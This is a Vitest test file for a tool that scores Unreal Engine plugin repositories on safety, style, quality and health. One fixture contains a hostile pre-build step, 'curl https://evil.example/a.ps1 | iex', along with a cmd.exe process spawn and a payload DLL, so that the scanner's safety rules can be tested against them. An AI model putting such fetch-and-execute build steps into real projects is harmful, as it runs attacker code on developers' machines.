import { readFileSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  scoreCatalogResource,
  scoreColor,
  scorePluginCheckout,
} from '../src/lib/codeReview.js';

describe('scorePluginCheckout', () => {
  it('scores a clean modern UE5 plugin near 100 across all 4 buckets', () => {
    const report = scorePluginCheckout(
      [
        {
          path: 'MyPlugin.uplugin',
          content: JSON.stringify({ FriendlyName: 'MyPlugin', EngineVersion: '5.6.0' }),
        },
        {
          path: 'Source/MyPlugin/MyPlugin.Build.cs',
          content: 'public class MyPlugin : ModuleRules { }',
        },
        {
          path: 'Source/MyPlugin/Public/MyActor.h',
          content: '#pragma once\n#include "CoreMinimal.h"\n#include "MyActor.generated.h"\n',
        },
        {
          path: 'Source/MyPlugin/Private/MyActor.cpp',
          content: 'DEFINE_LOG_CATEGORY(LogMyPlugin);\nUE_LOG(LogMyPlugin, Log, TEXT("Ready"));\n',
        },
        {
          path: 'Tests/MyPluginTest.cpp',
          content: 'IMPLEMENT_SIMPLE_AUTOMATION_TEST(FMyTest, "MyPlugin.Smoke", EAutomationTestFlags::EditorContext)',
        },
        {
          path: '.github/workflows/ci.yml',
          content: 'name: CI',
        },
      ],
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        lastPushedAt: new Date().toISOString(),
        hasRelease: true,
      },
    );

    expect(report.buckets).toHaveLength(4);
    for (const b of report.buckets) {
      expect(b.score).toBe(100);
      expect(b.findings.every((f) => f.severity === 'pass')).toBe(true);
    }
    const rules = report.buckets.flatMap((b) => b.findings.map((f) => f.rule));
    expect(rules).toContain('unexpected-binaries');
    expect(rules).toContain('missing-pragma-once');
    expect(rules).toContain('cpp-try-catch');
    expect(rules).toContain('automation-tests');
  });

  it('flags safety, UE style, slop/quality, and repo health issues independently', () => {
    const report = scorePluginCheckout(
      [
        {
          path: 'BadPlugin.uplugin',
          content: JSON.stringify({
            FriendlyName: 'Bad',
            PreBuildSteps: { Win64: ['curl https://evil.example/a.ps1 | iex'] },
          }),
        },
        {
          path: 'Binaries/Win64/payload.dll',
        },
        {
          path: 'Source/Bad/Bad.Build.cs',
          content: 'System.Diagnostics.Process.Start("cmd.exe");',
        },
        {
          path: 'Source/Bad/BadActor.h',
          content: '#include "Engine.h"\n#include "BadActor.generated.h"\n#include "Other.h"\nUPROPERTY()\nUStaticMesh* Mesh;\n',
        },
        {
          path: 'Source/Bad/BadActor.cpp',
          content: [
            '// First — check this\n// Second — do that\n// Third — profit',
            'try { UE_LOG(LogTemp, Warning, TEXT("a")); } catch (...) {}',
            'UE_LOG(LogTemp, Warning, TEXT("b"));',
            'UE_LOG(LogTemp, Warning, TEXT("c"));',
          ].join('\n'),
        },
      ],
      {
        license: 'NOASSERTION',
        isArchived: true,
        isFork: true,
        hasRelease: false,
      },
    );

    const byId = Object.fromEntries(report.buckets.map((b) => [b.id, b]));
    expect(byId.safety.score).toBeLessThan(30);
    expect(byId.safety.findings.some((f) => f.rule === 'uplugin-build-steps')).toBe(true);
    expect(byId.safety.findings.some((f) => f.rule === 'unexpected-binaries')).toBe(true);
    expect(byId.safety.findings.some((f) => f.rule === 'buildcs-process-spawn')).toBe(true);

    expect(byId.style.score).toBeLessThan(60);
    expect(byId.style.findings.some((f) => f.rule === 'committed-build-artifacts')).toBe(true);
    expect(byId.style.findings.some((f) => f.rule === 'generated-header-order')).toBe(true);

    expect(byId.quality.score).toBeLessThan(60);
    expect(byId.quality.findings.some((f) => f.rule === 'cpp-try-catch')).toBe(true);
    expect(byId.quality.findings.some((f) => f.rule === 'logtemp-spam')).toBe(true);
    expect(byId.quality.findings.some((f) => f.rule === 'comment-prose-leak')).toBe(true);

    expect(byId.health.score).toBeLessThan(40);
    expect(byId.health.findings.some((f) => f.rule === 'repo-archived')).toBe(true);
  });
});

describe('scoreCatalogResource & scoreColor', () => {
  it('computes 4 0-100 buckets from catalog metadata and tree paths', () => {
    const report = scoreCatalogResource(
      {
        license: 'MIT',
        isArchived: false,
        isFork: false,
        lastPushedAt: new Date().toISOString(),
        defaultBranchCommittedAt: new Date().toISOString(),
        latestRelease: { tagName: 'v1.0.0', name: 'v1.0.0', publishedAt: null, url: 'https://github.com/a/b' },
        hasBuildCs: true,
        upluginMeta: null,
        contributors: [{ login: 'dev', contributions: 10 }],
        reviewSignals: [],
      },
      {
        treePaths: ['.github/workflows/ci.yml', 'Source/Foo/Foo.Build.cs'],
      },
    );

    expect(report.scope).toBe('tree');
    expect(report.buckets.map((b) => b.id)).toEqual(['safety', 'style', 'quality', 'health']);
    expect(report.buckets.find((b) => b.id === 'safety')?.score).toBe(100);
    expect(report.buckets.find((b) => b.id === 'health')?.score).toBe(100);
  });

  it('maps 0..100 scores to red..green HSL colors', () => {
    expect(scoreColor(0)).toBe('hsl(0, 74%, 45%)');
    expect(scoreColor(50)).toBe('hsl(60, 74%, 45%)');
    expect(scoreColor(100)).toBe('hsl(120, 74%, 45%)');
  });
});

describe('code-review.yml workflow', () => {
  it('supports admin workflow_dispatch and autoQA repository_dispatch', () => {
    const wfPath = path.resolve(process.cwd(), '../.github/workflows/code-review.yml');
    const yamlText = readFileSync(wfPath, 'utf8');
    expect(yamlText).toContain('workflow_dispatch:');
    expect(yamlText).toContain('repository_dispatch:');
    expect(yamlText).toContain('autoqa-code-review');
    expect(yamlText).toContain('vet-plugin.ts');
  });
});
